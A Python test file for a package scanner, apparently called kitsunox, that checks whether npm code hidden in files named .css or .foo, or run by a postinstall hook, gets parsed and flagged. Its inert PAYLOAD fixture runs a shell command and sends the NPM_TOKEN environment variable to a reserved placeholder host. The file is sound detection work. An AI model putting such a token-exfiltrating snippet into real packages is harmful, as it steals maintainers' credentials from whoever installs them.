"""Step 4 W8: Stage 3 parses the files a package runs as code whatever their extension
(`require("./x.css")`, `node setup.foo`). Inert fixtures: the payload is never run, and its
host is reserved."""

import json
from pathlib import Path

from kitsunox.core.models import (
    Candidate,
    Change,
    PackageBatch,
    PackageVersionRef,
    PublishInfo,
    Severity,
    VersionSnapshot,
)
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.lang.javascript import Capability, FileCapabilities
from kitsunox.stages.ast import (
    CapabilityCache,
    Ecosystem,
    analyse_batch,
    code_change,
    find_code_files,
    profile,
    read,
)
from kitsunox.stages.code import CODE_RULES
from kitsunox.stages.triage import at_least

PAYLOAD = (
    b'const cp=require("child_process"); const h=require("https");\n'
    b'function go(){ cp.exec("id"); fetch("https://e.example.invalid",'
    b"{body:process.env.NPM_TOKEN}) }\ngo();\n"
)
NPM = Ecosystem(install_sources, load_sources, code_files)


def manifest(**fields: object) -> bytes:
    return json.dumps({"name": "kx", "version": "1.0.0", **fields}).encode()


def snap(version: str, files: dict[str, bytes]) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version=version),
        publish=PublishInfo(),
        manifest=json.loads(files["package.json"]),
    )


def capabilities_at(tree: dict[str, bytes], path: str) -> set[Capability]:
    after = read(tree, CapabilityCache(None), NPM, {}).after
    return {u.use.capability for u in after.uses if u.path == path}


def test_required_css_holding_js_gets_a_profile_and_its_capabilities() -> None:
    """The brief's test: `require('./x.css')` holding JavaScript is parsed, and its
    capabilities are the same as its `.js` twin's."""
    tree = {
        "package.json": manifest(main="index.js"),
        "index.js": b'require("./x.css")',
        "x.css": PAYLOAD,
    }
    twin = {**tree, "index.js": b'require("./x.js")', "x.js": PAYLOAD}
    del twin["x.css"]
    expected = {Capability.PROCESS, Capability.NETWORK}
    assert capabilities_at(tree, "x.css") == capabilities_at(twin, "x.js")
    assert expected <= capabilities_at(tree, "x.css")
    reading = read(tree, CapabilityCache(None), NPM, {})
    assert reading.code == {"x.css": "javascript"}
    assert reading.after.files_parsed == 2
    assert reading.load is not None and "x.css" in {u.path for u in reading.load.uses}
    # Before W8 (no `CodeFiles`): the file went unread.
    assert "x.css" not in {u.path for u in profile(tree, CapabilityCache(None)).uses}


def test_both_polyglot_probes_are_parsed() -> None:
    """polyglot2.py's two cases W7 leaves to W8: JS named `.css` and JS named `.foo`."""
    for path in ("a/s.css", "a/s.foo"):
        tree = {
            "package.json": manifest(main="index.js"),
            "index.js": f'require("./{path}")'.encode(),
            path: PAYLOAD,
        }
        assert {Capability.PROCESS, Capability.NETWORK} <= capabilities_at(tree, path)


def test_a_file_a_hook_runs_with_node_is_install_code() -> None:
    tree = {
        "package.json": manifest(scripts={"postinstall": "node setup.foo"}),
        "setup.foo": PAYLOAD,
    }
    reading = read(tree, CapabilityCache(None), NPM, {})
    assert reading.install is not None
    assert {u.path for u in reading.install.uses} == {"setup.foo"}
    assert set(reading.install_files) == {"setup.foo"}
    findings = [
        f
        for rule in CODE_RULES
        for f in rule.evaluate_code(
            code_change(
                snap("1.0.0", tree),
                tree,
                None,
                CapabilityCache(None),
                install_sources,
                build_commands=gyp_commands,
                load_entries=load_sources,
                code_files=code_files,
            )
        )
    ]
    install_code = [f for f in findings if f.rule_id == "npm.install-script-code"]
    assert install_code and at_least(install_code[0].severity, Severity.MEDIUM)


def test_a_base_with_the_same_file_gains_nothing(tmp_path: Path) -> None:
    base = {
        "package.json": manifest(main="index.js"),
        "index.js": b'require("./x.css")',
        "x.css": PAYLOAD,
    }
    new = {**base, "package.json": manifest(version="1.0.1", main="index.js")}
    gained = {**base, "x.css": b"a { color: red }"}
    cache = CapabilityCache(tmp_path / "ast.sqlite")
    same = code_change(snap("1.0.1", new), new, base, cache, install_sources, code_files=code_files)
    assert same.added == frozenset()
    grew = code_change(snap("1.0.1", base), base, gained, cache, code_files=code_files)
    assert {Capability.PROCESS, Capability.NETWORK} <= grew.added


def test_analyse_batch_uses_the_code_files(tmp_path: Path) -> None:
    base = {"package.json": manifest(main="index.js"), "index.js": b"module.exports = 1"}
    new = {
        "package.json": manifest(version="1.0.1", main="index.js"),
        "index.js": b'require("./theme.css")',
        "theme.css": PAYLOAD,
    }
    trees = {"1.0.0": base, "1.0.1": new}
    batch = PackageBatch(
        ecosystem="npm",
        name="kx",
        base=snap("1.0.0", base),
        versions=(Candidate(change=Change(new=snap("1.0.1", new), previous=snap("1.0.0", base))),),
    )

    def run(**wiring: object) -> list[tuple[str, tuple[str | None, ...]]]:
        (version,) = analyse_batch(
            batch,
            lambda s: trees[s.ref.version],
            CapabilityCache(None),
            CODE_RULES,
            install_entries=install_sources,
            build_commands=gyp_commands,
            load_entries=load_sources,
            **wiring,  # type: ignore[arg-type]
        ).versions
        return [(f.rule_id, tuple(e.path for e in f.evidence)) for f in version.findings]

    assert run() == []  # by name alone the payload is not read
    gained = dict(run(code_files=code_files))["code.capability-gained"]
    assert "theme.css" in gained


def test_each_file_is_looked_up_once(tmp_path: Path) -> None:
    tree = {
        "package.json": manifest(main="index.js", scripts={"postinstall": "node index.js"}),
        "index.js": b'require("./x.css")',
        "x.css": PAYLOAD,
    }
    calls: list[tuple[bytes, str]] = []

    class Counting(CapabilityCache):
        def get(self, content: bytes, language: str) -> FileCapabilities:
            calls.append((content, language))
            return super().get(content, language)

    reading = read(tree, Counting(None), NPM, {})
    assert reading.install is not None and reading.load is not None
    assert sorted(calls) == sorted([(tree["index.js"], "javascript"), (PAYLOAD, "javascript")])


def test_without_an_ecosystem_finder_nothing_extra_is_parsed() -> None:
    tree = {"index.js": b'require("./x.css")', "x.css": PAYLOAD}
    assert find_code_files(tree, CapabilityCache(None), None) == {}
    assert read(tree, CapabilityCache(None), Ecosystem(), {}).code == {}
